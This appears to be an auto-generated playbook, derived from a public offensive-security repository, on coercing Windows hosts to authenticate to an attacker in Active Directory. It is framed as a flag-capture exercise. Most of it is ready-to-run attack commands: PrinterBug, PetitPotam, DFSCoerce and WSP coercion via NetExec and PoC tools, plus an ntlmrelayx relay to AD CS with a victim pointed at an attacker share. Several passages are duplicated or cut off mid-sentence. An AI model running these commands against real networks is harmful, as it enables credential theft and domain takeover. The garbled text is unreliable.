# Internal - Coerce

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3729AD0055510E55`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/internal-relay-coerce.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-relay-coerce.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Server-side SMB signing has been enabled on domain controllers Server-side SMB signing is still not required by default on non-DC Windows server

## Concept

Server-side SMB signing has been enabled on domain controllers Server-side SMB signing is still not required by default on non-DC Windows server

## Objective

Reproduce the documented solution for Internal - Coerce and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- EPA
- WebClient Service
- MS-RPRN - PrinterBug
- MS-RPRN - PrinterBug (command 2)

## Tools

python, file, crackmapexec

## Phases

### analysis: EPA

zyn3rgy/RelayInformer - Python and BOF utilites to the determine EPA enforcement levels of popular NTLM relay targets from the offensive perspective.

```bash
uv run relayinformer mssql --target {target_ip} --user USER --password PASSWORD
uv run relayinformer http --url http://{target_ip}/page --user USER --password PASSWORD
uv run relayinformer ldap --method BOTH --dc-ip {target_ip} --user USER --password PASSWORD
uv run relayinformer ldap --method LDAPS --dc-ip {target_ip} --user USER --password PASSWORD
```

### analysis: WebClient Service

On Windows workstations, the WebClient service is installed by default. On Windows servers, it is not installed by default Enable WebClient: WebClient service can be enabled on the machine using several techniques: Mapping a WebDav server using net command : net use ... Typing anything into the explorer address bar that isn't a local file or directory Browsing to a directory or share that has a file with a .searchConnector-ms extension located inside. Microsoft Outlook false true {91475FE5-586B-

```bash
nxc smb  -u 'user' -p 'pass' -M webdav
```

### analysis: MS-RPRN - PrinterBug

Tools: leechristensen/SpoolSample - PoC tool to coerce Windows hosts authenticate to other machines via the MS-RPRN RPC interface. Examples: Checking if the Spooler Service is running.

```bash
poetry run nxc smb {target_ip}/24 -u username -p password -M coerce_plus -o METHOD=PrinterBug
```

### analysis: MS-RPRN - PrinterBug (command 2)

Tools: leechristensen/SpoolSample - PoC tool to coerce Windows hosts authenticate to other machines via the MS-RPRN RPC interface. Examples: Checking if the Spooler Service is running.

```bash
nxc smb  -u 'user' -p 'pass' -M spooler
```

### analysis: MS-EFSR - PetitPotam

The tools use the LSARPC named pipe with interface c681d488-d850-11d0-8c52-00c04fd90f7e because it's more prevalent. But it's possible to trigger with the EFSRPC named pipe and interface df1941c5-fe89-4e79-bf10-463657acf44d. Tools: topotam/PetitPotam - PoC tool to coerce Windows hosts to authenticate to other machines via MS-EFSRPC EfsRpcOpenFileRaw or other functions. Examples:

```bash
poetry run nxc smb {target_ip}/24 -u username -p password -M coerce_plus -o METHOD=PetitPotam
```

### analysis: MS-DFSNM - DFS Coercion

DFS Coerce (MS-DFSNM abuse) is a technique to force a Windows system to authenticate to an attacker-controlled machine by abusing the DFS Namespace Management RPC interface. Tools: Wh04m1001/DFSCoerce - PoC for MS-DFSNM coerce authentication using NetrDfsRemoveStdRoot and NetrDfsAddStdRoot methods. Examples:

```bash
python3 dfscoerce.py -u username -d domain.local {target_ip} {target_ip}
poetry run nxc smb {target_ip}/24 -u username -p password -M coerce_plus -o METHOD=DFSCoerce
```

### analysis: MS-WSP - WSP Coercion

The wsearch service is only enabled by default on workstations, and has been disabled on servers since Server 2016. Only SMB connections can be coerced with WSP. Tools: slemire/WSPCoerce - PoC to coerce authentication from Windows hosts using MS-WSP. RedTeamPentesting/wspcoerce - wspcoerce coerces a Windows computer account via SMB to an arbitrary target using MS-WSP. Examples: Can't use an IP address for the target, use a short hostname only (no FQDN) Make sure to use a hostname or FQDN for the

```bash
WSPCoerce.exe  
WSPCoerce.exe labsw1 {target_ip}
WSPCoerce.exe labsw1 labsrv1

wspcoerce 'lab.redteam/rtpttest:test1234!@{target_ip}' "file:////attacksystem/share"
ntlmrelayx.py -t "http://{target_ip}/certsrv/" -debug -6 -smb2support --adcs
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/internal-relay-coerce.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-relay-coerce.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
